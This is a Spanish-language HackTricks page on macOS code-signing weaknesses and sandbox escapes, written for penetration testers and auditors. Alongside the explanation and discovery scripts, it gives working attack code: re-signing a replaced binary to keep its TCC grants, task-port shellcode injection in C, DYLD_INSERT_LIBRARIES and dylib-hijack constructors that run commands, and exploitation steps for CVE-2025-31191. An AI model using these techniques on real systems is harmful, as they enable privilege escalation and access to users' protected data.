# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Debilidades de la firma de código de macOS y escapes del sandbox

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Binarios firmados ad hoc

### <span class="translation-source-anchor" id="basic-information"></span>Información básica

La **firma ad hoc** (`CS_ADHOC`) crea una firma de código **sin cadena de certificados**. Aun así, calcula un hash del código firmado, por lo que la validación puede detectar modificaciones, pero no proporciona una identidad de desarrollador que otro componente pueda autenticar. Reemplazar y volver a firmar el ejecutable produce un CodeDirectory/CDHash diferente.<sup>[[1]](#references)[[4]](#references)</sup>

En los Mac con Apple Silicon, todos los ejecutables requieren como mínimo una firma ad hoc. Esto significa que encontrarás firmas ad hoc en muchas herramientas de desarrollo, paquetes de Homebrew y utilidades de terceros.

### <span class="translation-source-anchor" id="why-this-matters"></span>Por qué importa

- **No hay identidad verificable del firmante** : las comprobaciones que solo aceptan una ruta, un estado ad hoc o un identificador sin fijar no pueden determinar quién produjo el binario.
- Los binarios ad hoc de terceros ubicados en **posiciones privilegiadas** (FDA, demonios, auxiliares) son objetivos prioritarios si se puede escribir en el archivo o en un directorio superior.
- Una comprobación basada en CDHash, designated requirement o un requisito de TCC **sí** detecta el reemplazo. Puede que una política basada en la ruta no lo haga; inspecciona el requisito real y vuelve a probar la concesión, en lugar de dar por hecho que se mantiene tras volver a firmar.

### <span class="translation-source-anchor" id="discovery"></span>Detección

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Ataque: reemplazo de binarios

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Procesos depurables (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Información básica

El derecho **`com.apple.security.get-task-allow`** (o la marca `CS_GET_TASK_ALLOW`) permite que un depurador autorizado obtenga el puerto de tarea del proceso, incluso cuando normalmente el Runtime endurecido lo impediría. Un depurador que lo consiga puede leer la memoria, modificar registros, inyectar código y controlar la ejecución.<sup>[[3]](#references)</sup>

Esto está previsto **solo para compilaciones de desarrollo**. Sin embargo, algunos binarios de terceros incluyen este derecho en producción.

> [!CAUTION]
> Un binario de producción con `get-task-allow` constituye una potente vía de explotación. `taskgated`, la identidad del proceso llamante, el sandbox, los derechos del depurador y la autorización de las herramientas de desarrollo siguen influyendo en si un cliente concreto puede obtener el puerto de tarea; prueba tanto con `lldb`/`debugserver` como con el inyector previsto. Una vez que se consigue adjuntar el depurador, el código inyectado se ejecuta con los derechos, las concesiones de TCC y el contexto de seguridad del proceso objetivo.

### <span class="translation-source-anchor" id="discovery-1"></span>Detección

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Ataque: inyección mediante el puerto de tarea

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Sin validación de bibliotecas + entorno DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Anulación de la validación de bibliotecas en tiempo de ejecución

El derecho privado **`com.apple.private.security.clear-library-validation`** no deshabilita la validación de bibliotecas al iniciar el proceso. En cambio, permite que el proceso se invoque a sí mismo con `csops(..., CS_OPS_CLEAR_LV, ...)` durante la ejecución. XNU borra entonces `CS_REQUIRE_LV | CS_FORCED_LV`, siempre que quien realiza la llamada tenga el derecho y cumpla las comprobaciones adicionales del controlador. Por consiguiente, un proceso puede convertirse en un objetivo viable para la inyección de bibliotecas solo después de llegar a la ruta de código que borra la validación de bibliotecas.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>La combinación letal

Cuando un binario tiene **ambos**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (carga cualquier dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (acepta variables de entorno DYLD)

Esta combinación permite inyectar código de gran valor porque el Runtime endurecido permite tanto la biblioteca no confiable como la variable de entorno DYLD. El contexto de inicio aún puede eliminar las variables DYLD (por ejemplo, en rutas de ejecución protegidas o privilegiadas), así que verifica la invocación exacta en lugar de tratar el par de derechos como algo incondicional.

### <span class="translation-source-anchor" id="discovery-2"></span>Detección

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Ataque: inyección mediante DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Excepciones temporales de la zona protegida

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Cómo debilitan la zona protegida

Las excepciones temporales de la zona protegida (`com.apple.security.temporary-exception.*`) abren brechas en App Sandbox:<sup>[[2]](#references)</sup>

| Excepción | Qué permite |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Conectarse a servicios XPC/Mach de todo el sistema |
| `temporary-exception.files.absolute-path.read-write` | Leer y escribir archivos fuera del contenedor de la app |
| `temporary-exception.iokit-user-client-class` | Abrir conexiones de cliente de usuario de IOKit |
| `temporary-exception.shared-preference.read-only` | Leer las preferencias de otras apps |
| `temporary-exception.files.home-relative-path.read-write` | Acceder a rutas relativas a `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Las excepciones de búsqueda de Mach = primitiva para escapar de la zona protegida

La excepción más peligrosa es **mach-lookup** : permite que una app en sandbox se comunique con daemons con privilegios:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Ataque: escape del sandbox mediante Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Las comprobaciones de firma de código no garantizan la integridad del cliente XPC

Un servicio XPC puede autenticar una conexión extrayendo el estado de firma de código de su token de auditoría y aceptando un **binario de plataforma** de Apple o un cliente que incluya `CS_REQUIRE_LV`/`CS_FORCED_LV`. Estas pruebas describen el ejecutable y determinados indicadores del proceso; no demuestran que el espacio de direcciones actual contenga únicamente código de confianza. Las investigaciones sobre los servicios de ImageCapture demostraron que un binario de Apple susceptible de inyección, como `/bin/ls`, podía cargar una biblioteca dylib del atacante mediante `DYLD_INSERT_LIBRARIES` y luego conectarse como cliente de plataforma. También se eludió una comprobación posterior de los indicadores de validación de bibliotecas antes de que Apple modificara el servicio para exigir su autorización privada mediante un derecho en macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Flujo de trabajo de auditoría ofensiva

1. Analiza mediante ingeniería inversa `listener:shouldAcceptNewConnection:` (o el controlador XPC equivalente de bajo nivel) e identifica las decisiones basadas únicamente en `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` o `CS_FORCED_LV`.
2. Enumera los clientes firmados por Apple que pueden comunicarse mediante el protocolo y luego examina el Runtime reforzado y los derechos. Una firma de plataforma por sí sola no demuestra que la inyección de DYLD esté bloqueada.
3. Prueba el candidato en la **versión de macOS objetivo**. Si se carga una dylib de constructor, realiza la conexión con el servicio desde ese constructor para que el token de auditoría pertenezca al proceso de plataforma aceptado.
4. Vuelve a probar cada parche del proveedor: añadir otro indicador mutable del estado del proceso a la misma decisión de autorización podría no eliminar la primitiva del diputado confundido.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> El comportamiento de DYLD, las políticas de AMFI y las comprobaciones del lado del servicio varían entre las versiones de macOS. Que falle en un host con todos los parches instalados no demuestra que la misma cadena de ataque fallara en la versión vulnerable.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Falsificación de marcadores de seguridad con ámbito (CVE-2025-31191)

Los marcadores de seguridad con ámbito conservan la selección de archivos del usuario entre ejecuciones. Una extensión de sandbox está vinculada al arranque, por lo que `ScopedBookmarkAgent` la valida y crea un marcador de larga duración autenticado mediante HMAC; cuando la app presenta más tarde ese marcador, el agente lo valida y emite una nueva extensión de sandbox. El secreto de firma se almacena en el llavero de inicio de sesión y se deriva una clave por app mediante el identificador del paquete.<sup>[[7]](#references)</sup>

En los sistemas afectados, la ACL del llavero impedía que un proceso no confiable **leyera** el secreto `com.apple.scopedbookmarksagent.xpc`, pero no que lo eliminara. Una app comprometida dentro del sandbox podía sustituir el elemento por un secreto conocido y una ACL controlada por el atacante, derivar la clave HMAC específica de la app, falsificar entradas en el archivo plist de marcadores del contenedor modificable y pedir a `ScopedBookmarkAgent` que las intercambiara por extensiones de acceso a archivos. Esto convertía cualquier aplicación en sandbox que usara marcadores de seguridad con ámbito en una posible vía de escape del sandbox con acceso arbitrario a archivos, sin necesidad de interactuar de nuevo con el selector de archivos. Apple corrigió el problema en las actualizaciones de seguridad del 31 de marzo de 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Clasificación inicial y cadena de ataque

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

La secuencia de explotación en un host vulnerable es:

1. Obtén ejecución de código dentro de una app en sandbox que use marcadores persistentes con ámbito.
2. Reemplaza el elemento de firma de llavero del agente por un secreto conocido y una ACL permisiva.
3. Calcula `HMAC-SHA256(key=known_secret, data=bundle_id)` y falsifica un marcador para una ruta útil en el almacén de marcadores escribible de la app.
4. Activa la ruta normal de resolución de marcadores de la aplicación para que `ScopedBookmarkAgent` devuelva una extensión de sandbox.
5. Usa el nuevo acceso a archivos para sobrescribir un destino de ejecución o de datos fuera del sandbox disponible para ese usuario.

Esta es una **técnica para versiones parcheadas**: úsala para entender el límite de confianza y evaluar sistemas sin parchear, no como una suposición sobre las versiones actuales. Para las pruebas actuales, céntrate en el análisis de marcadores, la vinculación de identidad, el ciclo de vida de los elementos del llavero y el comportamiento de intermediario confundido del agente.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Derechos privados de Apple

### <span class="translation-source-anchor" id="what-they-are"></span>Qué son

Los derechos que llevan el prefijo `com.apple.private.*` identifican capacidades privadas. **No deduzcas que la firma empresarial, MDM o la distribución fuera de la App Store los autorizan.** En macOS, los derechos restringidos requieren autorización en un perfil de aprovisionamiento; algunos derechos públicos de App Sandbox y Hardened Runtime no tienen restricciones. Una clave mostrada por `codesign` es una declaración, no una prueba de que el aprovisionamiento la autorice ni de que una operación protegida vaya a tener éxito.<sup>[[8]](#references)</sup>

Consulta el [catálogo de derechos peligrosos](macos-dangerous-entitlements.md) para conocer los requisitos previos específicos de cada capacidad y la diferencia entre los derechos del lado del depurador y los del lado del objetivo.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Derechos privados peligrosos

| Autorización | Capacidad |
|---|---|
| `com.apple.private.tcc.manager` | Lectura y escritura completas de la base de datos TCC |
| `com.apple.private.tcc.allow` | Acceso a servicios TCC específicos |
| `com.apple.private.security.no-sandbox` | Ejecutar sin sandbox |
| `com.apple.private.iokit` | Acceso directo a controladores IOKit |
| `com.apple.private.kernel.\*` | Acceso a la interfaz del kernel |
| `com.apple.private.xpc.launchd.job-label` | Registrar y gestionar trabajos de launchd |
| `com.apple.rootless.install` | Escribir en rutas protegidas por SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Detección

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Perfiles de sandbox personalizados (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Qué son

Los binarios pueden distribuirse con **perfiles de sandbox personalizados** escritos en SBPL (Seatbelt Profile Language). Estos perfiles pueden ser más restrictivos O **más permisivos** que el App Sandbox predeterminado.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Auditoría de perfiles personalizados

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Rutas de biblioteca con permisos de escritura

### <span class="translation-source-anchor" id="what-they-are-2"></span>Qué son

Cuando un binario carga una biblioteca dinámica desde una ruta en la que el usuario actual puede **escribir**, la biblioteca puede reemplazarse por código malicioso.

### <span class="translation-source-anchor" id="discovery-4"></span>Detección

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Ataque: reemplazo de dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Apple Developer — Guía de firma de código](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Entorno aislado de apps](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Derechos](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (operaciones `CS_OPS_*` y `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (controlador de `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Una nueva era de escapes del sandbox de macOS: análisis de una superficie de ataque desatendida y descubrimiento de más de 10 vulnerabilidades nuevas](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Análisis de CVE-2025-31191: escape del sandbox de macOS mediante marcadores con ámbito de seguridad](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Dentro de la firma de código: perfiles de aprovisionamiento](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
